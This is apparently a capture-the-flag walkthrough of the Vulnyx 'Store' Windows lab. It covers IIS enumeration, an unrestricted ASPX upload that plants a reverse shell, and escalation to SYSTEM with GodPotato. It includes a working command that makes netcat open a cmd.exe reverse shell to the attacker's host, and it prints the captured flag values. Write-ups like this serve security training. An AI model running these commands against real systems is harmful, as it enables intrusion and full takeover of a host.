---

title: "Vulnyx Store Writeup | Prom3thean"
description: "A Vulnyx Store walkthrough covering IIS directory enumeration, unrestricted ASPX file upload, reverse shell exploitation, SeImpersonatePrivilege abuse, and SYSTEM privilege escalation using GodPotato."
head:

- - meta
  - property: og:type
    content: article
- - meta
  - property: og:site_name
    content: Prom3thean
- - meta
  - property: og:title
    content: "Vulnyx Store Writeup | Prom3thean"
- - meta
  - property: og:description
    content: "A walkthrough covering IIS enumeration, ASPX file upload exploitation, SeImpersonatePrivilege abuse, and SYSTEM escalation using GodPotato."

---

# Store - vulnyx.com

![banner](assets/store/image.png)

## Recon

### Nmap

```bash
nmap -sCV 192.168.8.197  
Starting Nmap 7.92 ( https://nmap.org ) at 2026-12-01 09:02 EST
Nmap scan report for STORE.Store (192.168.8.197)
Host is up (0.00026s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT    STATE SERVICE       VERSION
80/tcp  open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: IIS Windows Server
135/tcp open  msrpc         Microsoft Windows RPC
139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds?
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: 2h59m58s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: STORE, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:a2:24:f1 (Oracle VirtualBox virtual NIC)
| smb2-time: 
|   date: 2026-12-01T17:02:32
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.42 seconds

```


Port `80 (HTTP)`, `135 (RPC)`, `139 (NETBIOS)` and `445 (SMB)` are open.


### SMB

```bash
nxc smb 192.168.8.197 -u '' -p ''
SMB         192.168.8.197   445    STORE            [*] Windows 10 / Server 2019 Build 17763 x64 (name:STORE) (domain:Store) (signing:False) (SMBv1:False)
SMB         192.168.8.197   445    STORE            [-] Store\: STATUS_ACCESS_DENIED 

nxc smb 192.168.8.197 -u 'guest' -p ''
SMB         192.168.8.197   445    STORE            [*] Windows 10 / Server 2019 Build 17763 x64 (name:STORE) (domain:Store) (signing:False) (SMBv1:False)
SMB         192.168.8.197   445    STORE            [-] Store\guest: STATUS_ACCOUNT_DISABLED 
```

SMB anonymous and guest access are disabled. So i started to enumerate the web server.


### HTTP - IIS Web Server

![](assets/store/file-20261201090851995.png)


I' ran `gobuster` to discover hidden directories with a targeted wordlist for IIS web servers.

```bash
gobuster dir -u http://192.168.8.197 -w /usr/share/seclists/Discovery/Web-Content/Web-Servers/IIS.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.8.197
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/Web-Servers/IIS.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
aspnet_client/       (Status: 403) [Size: 1233]
aspnet_files/        (Status: 200) [Size: 1602]
_AuthChangeUrl?      (Status: 400) [Size: 3420]
domcfg.nsf/?open     (Status: 400) [Size: 3420]
iisstart.htm         (Status: 200) [Size: 703]
iisstart.png         (Status: 200) [Size: 99710]
```


![](assets/store/file-20261201091708771.png)


There is a image uploading component .I ran gobuster again on `aspnet_files/` directory and find out these images are uploaded to `aspnet_files/uploads`  directory


```bash
gobuster dir -u http://192.168.8.197/aspnet_files -w /usr/share/seclists/Discovery/Web-Content/common.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.8.197/aspnet_files
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
uploads              (Status: 301) [Size: 165] [--> http://192.168.8.197/aspnet_files/uploads/]
```

## Foothold

We can upload any file type we want there is no restrictions in place. So i uploaded [this](https://github.com/borjmz/aspx-reverse-shell/blob/master/shell.aspx) aspx reverse shell and got a shell as `iis apppool\defaultapppool` user.


```bash
curl http://192.168.8.197/aspnet_files/uploads/shell.aspx
```


```bash
 penelope 
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.8.156 • 192.168.240.1 • 192.168.56.1 • 10.10.10.1 • 192.168.60.1 • 172.17.0.1
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => STORE 192.168.8.197 Microsoft_Windows_Server_2019_Standard_Evaluation-x64-based_PC 👤 iis apppool\defaultapppool 😍 Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/elliot/.penelope/sessions/STORE~192.168.8.197-Microsoft_Windows_Server_2019_Standard_Evaluation-x64-based_PC/2026_12_01-09_29_52-594-iis apppool_defaultapppool.log
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
c:\windows\system32\inetsrv>whoami
whoami
iis apppool\defaultapppool
```


```cmd
c:\windows\system32\inetsrv>cd C:\Users
cd C:\Users

C:\Users>dir
dir
 Volume in drive C has no label.
 Volume Serial Number is 3C1C-3B72

 Directory of C:\Users

10/11/2025  09:14 AM    <DIR>          .
10/11/2025  09:14 AM    <DIR>          ..
10/10/2025  06:36 PM    <DIR>          .NET v4.5
10/10/2025  06:36 PM    <DIR>          .NET v4.5 Classic
10/10/2025  06:31 PM    <DIR>          Administrator
10/10/2025  09:19 AM    <DIR>          Public
10/11/2025  09:14 AM                70 user.txt
               1 File(s)             70 bytes
               6 Dir(s)  42,351,894,528 bytes free

C:\Users>more user.txt
more user.txt
7ede9208d3ea521bb3fa5e225ba53607
```

---

## Privilege Escalation


```cmd
C:\Users>whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

We have `SeImpersonatePrivilege` privilege.This can be abused using well know potato attacks.

```cmd
C:\Users>systeminfo
systeminfo

Host Name:                 STORE
OS Name:                   Microsoft Windows Server 2019 Standard Evaluation
OS Version:                10.0.17763 N/A Build 17763
```

Because this is a windows server 2019 . I am going to use [GodPotato](https://github.com/BeichenDream/GodPotato) attack.There is `.NET4.5` in `C:\Users` directory so i downloaded `GodPotato-NET4.exe` version and transferred it to the box.

```cmd
C:\Windows\Temp>GodPotato-NET4.exe -cmd "cmd /c whoami"
GodPotato-NET4.exe -cmd "cmd /c whoami"
[*] CombaseModule: 0x140711132594176
[*] DispatchTable: 0x140711134900336
[*] UseProtseqFunction: 0x140711134276560
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\56539cf4-4e9a-478f-be6a-f74efad53c68\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000e802-0c5c-ffff-4d4d-183050f58e98
[*] DCOM obj OXID: 0x933ef3f119fc9e97
[*] DCOM obj OID: 0xcce3e54416978db9
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 736 Token:0x800  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 3092
nt authority\system
```

The GodPotato attack works so i transfered `nc.exe` to the box and got a shell as system user.


```cmd
C:\Windows\Temp> GodPotato-NET4.exe -cmd "C:\Windows\Temp\nc64.exe -t -e C:\Windows\System32\cmd.exe 192.168.8.156 4445"
GodPotato-NET4.exe -cmd "C:\Windows\Temp\nc64.exe -t -e C:\Windows\System32\cmd.exe 192.168.8.156 4445"
[*] CombaseModule: 0x140711132594176
[*] DispatchTable: 0x140711134900336
[*] UseProtseqFunction: 0x140711134276560
[*] UseProtseqFunctionParamCount: 6
[*] HookRPC
[*] Start PipeServer
[*] CreateNamedPipe \\.\pipe\b9d61ebe-b5b3-4980-840d-f26121e8a2f3\pipe\epmapper
[*] Trigger RPCSS
[*] DCOM obj GUID: 00000000-0000-0000-c000-000000000046
[*] DCOM obj IPID: 0000d402-0934-ffff-c76c-75eb06334d2b
[*] DCOM obj OXID: 0x58b52181b4c8ffb6
[*] DCOM obj OID: 0x2b23c758b65e1422
[*] DCOM obj Flags: 0x281
[*] DCOM obj PublicRefs: 0x0
[*] Marshal Object bytes len: 100
[*] UnMarshal Object
[*] Pipe Connected!
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 736 Token:0x800  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] UnmarshalObject: 0x80070776
[*] CurrentUser: NT AUTHORITY\SYSTEM
[*] process start with pid 1448

```


```cmd
 nc -lnvp 4445
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::4445
Ncat: Listening on 0.0.0.0:4445
Ncat: Connection from 192.168.8.197.
Ncat: Connection from 192.168.8.197:49684.
Microsoft Windows [Version 10.0.17763.3650]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\Temp>whoami
whoami
nt authority\system

C:\Windows\Temp>cd C:\Users\administrator\Desktop
cd C:\Users\administrator\Desktop

C:\Users\Administrator\Desktop>dir 
dir
 Volume in drive C has no label.
 Volume Serial Number is 3C1C-3B72

 Directory of C:\Users\Administrator\Desktop

10/11/2025  09:15 AM    <DIR>          .
10/11/2025  09:15 AM    <DIR>          ..
10/11/2025  09:15 AM                70 root.txt
               1 File(s)             70 bytes
               2 Dir(s)  42,339,889,152 bytes free

C:\Users\Administrator\Desktop>type root.txt
type root.txt
d6673e2115919aba19520385caedc4ab

```